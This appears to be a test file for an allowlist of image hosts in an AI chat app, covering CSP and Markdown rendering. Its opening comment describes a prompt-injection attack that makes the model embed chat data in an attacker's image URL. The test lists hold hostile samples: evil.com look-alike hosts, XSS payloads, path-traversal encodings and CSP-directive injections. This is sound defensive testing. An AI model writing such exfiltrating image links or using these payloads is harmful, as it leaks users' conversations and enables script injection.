// imageHosts: the URL prefixes whose images load inline (CSP img-src and the
// Markdown renderer). A prompt-injected page can make the model write
// ![](https://attacker/?d=<chat data>), and an image loads with no click, so
// an image loads only from a prefix an attacker cannot read the logs of.
// These are the checks that keep everything else a link.
import test from 'node:test';
import assert from 'node:assert/strict';
import { imageAllowed, imageHostProblems } from '../shared/image_hosts.ts';
import { configProblems } from '../server/config/config.ts';
import { securityHeaders, SECURITY_HEADERS } from '../server/http.ts';

const MEALIE = 'https://mealie.sirddail.net/api/media/recipes/';
const KROGER = 'https://www.kroger.com/product/images/';
const HOSTS = [MEALIE, KROGER];

test('a URL under an allowed prefix is allowed', () => {
  assert.equal(imageAllowed(`${MEALIE}2bf147ab-dfae-4338-bd97-667f897d6cc8/images/tiny-original.webp`, HOSTS), true);
  assert.equal(imageAllowed(`${KROGER}xlarge/front/0001111041700`, HOSTS), true);
});

test('anything else is not', () => {
  const refused = [
    'https://mealie.sirddail.net.evil.com/api/media/recipes/x/images/a.webp', // look-alike host
    'https://evil.com/api/media/recipes/x.webp',
    'http://mealie.sirddail.net/api/media/recipes/x/images/a.webp',            // not https
    'javascript:alert(1)',
    'data:image/svg+xml,<svg onload=alert(1)>',
    '//mealie.sirddail.net/api/media/recipes/x.webp',                          // protocol-relative
    '/api/media/recipes/x.webp',
    'https://mealie.sirddail.net@evil.com/api/media/recipes/x.webp',           // userinfo: the host is evil.com
    'https://user@mealie.sirddail.net/api/media/recipes/x.webp',
    'https://mealie.sirddail.net/api/media/other/x.webp',                      // same host, other path
    'https://mealie.sirddail.net/api/media/recipes',                           // the prefix without its slash
    'https://www.kroger.com/product/images/../../search?q=x',                  // climbs out once normalised
    'https://www.kroger.com/product/images/%2e%2e/%2e%2e/x',
    'https://www.kroger.com/product/images/x/..%2f..%2f..%2fy',
    'https://www.kroger.com/product/images\\..\\x',
    'https://WWW.KROGER.COM/product/images/x',                                 // not as the browser spells it
    `${KROGER}xlarge/front/1?d=secret`,                                        // carries data
    `${KROGER}xlarge/front/1#d=secret`,
    `${KROGER}xlarge/front/1?`,
    ` ${KROGER}x`,
    `${KROGER}x y`,
    'not a url'
  ];
  for (const url of refused) assert.equal(imageAllowed(url, HOSTS), false, url);
});

test('a prefix that is not valid allows nothing, even if the URL starts with it', () => {
  assert.equal(imageAllowed('https://mealie.sirddail.net.evil.com/x', ['https://mealie.sirddail.net']), false);
  assert.equal(imageAllowed('https://a.example/x', ['https:']), false);
});

test('an empty list allows nothing', () => {
  assert.equal(imageAllowed(`${KROGER}x`, []), false);
  assert.equal(imageAllowed(`${KROGER}x`, undefined), false);
});

test('a prefix must be an https origin and a path ending in /, as the browser spells it', () => {
  assert.deepEqual(imageHostProblems(HOSTS), []);
  assert.deepEqual(imageHostProblems([]), []);
  assert.deepEqual(imageHostProblems(['https://img.example:8443/']), []);
  const bad = [
    'http://mealie.sirddail.net/api/',     // not https
    'https://mealie.sirddail.net/api',     // no trailing slash: CSP would match one file only
    'https://mealie.sirddail.net',         // no path at all
    'https://*.kroger.com/',               // no wildcards
    'https://www.kroger.com/a;script-src *;/', // would end the CSP directive
    "https://www.kroger.com/a'/",
    'https://www.kroger.com/a b/',
    'https://www.kroger.com/a,b/',
    'https://www.kroger.com/a/?x/',
    'https://www.kroger.com/a/#x/',
    'https://u@www.kroger.com/a/',
    'https://www.kroger.com/a/../',
    'https://WWW.kroger.com/a/',
    "'self'",
    '*',
    ''
  ];
  for (const p of bad) assert.equal(imageHostProblems([p]).length, 1, p);
  assert.equal(imageHostProblems('https://a.example/').length, 1, 'not a list');
  assert.equal(imageHostProblems([42]).length, 1, 'not a string');
});

test('the config refuses a bad imageHosts and takes a good one', () => {
  assert.deepEqual(configProblems({ imageHosts: HOSTS }), []);
  assert.ok(configProblems({ imageHosts: ['http://a.example/'] }).some((p) => p.startsWith('imageHosts')));
  assert.ok(configProblems({ imageHosts: 'https://a.example/' }).some((p) => p.startsWith('imageHosts')));
});

const imgSrc = (headers) => headers['content-security-policy'].split('; ').find((d) => d.startsWith('img-src '));

test('img-src adds exactly the configured prefixes', () => {
  assert.equal(imgSrc(securityHeaders(HOSTS)), `img-src 'self' data: blob: ${MEALIE} ${KROGER}`);
});

test('with no prefixes the headers are the upstream ones', () => {
  assert.deepEqual(securityHeaders([]), SECURITY_HEADERS);
  assert.deepEqual(securityHeaders(), SECURITY_HEADERS);
  assert.equal(imgSrc(SECURITY_HEADERS), "img-src 'self' data: blob:");
});

test('a prefix that slipped past the config never reaches the header', () => {
  assert.equal(imgSrc(securityHeaders(['https://a.example/x;script-src *;/', "'unsafe-inline'"])), "img-src 'self' data: blob:");
});

test('the server sends the configured img-src on every response', async () => {
  const { start } = await import('../server/server.ts');
  const srv = await start({ port: 0, host: '127.0.0.1', configFile: false, mcpServers: {}, dbPath: ':memory:',
    config: { authMode: 'local', baseUrl: 'http://127.0.0.1:9/v1', apiKey: 'k', imageHosts: HOSTS } });
  try {
    const res = await fetch(`http://127.0.0.1:${srv.address().port}/api/config`);
    const csp = res.headers.get('content-security-policy');
    assert.match(csp, new RegExp(`img-src 'self' data: blob: ${MEALIE} ${KROGER}(;|$)`));
    assert.deepEqual((await res.json()).imageHosts, HOSTS, 'the page gets the list to render with');
  } finally {
    await srv.shutdown();
  }
});
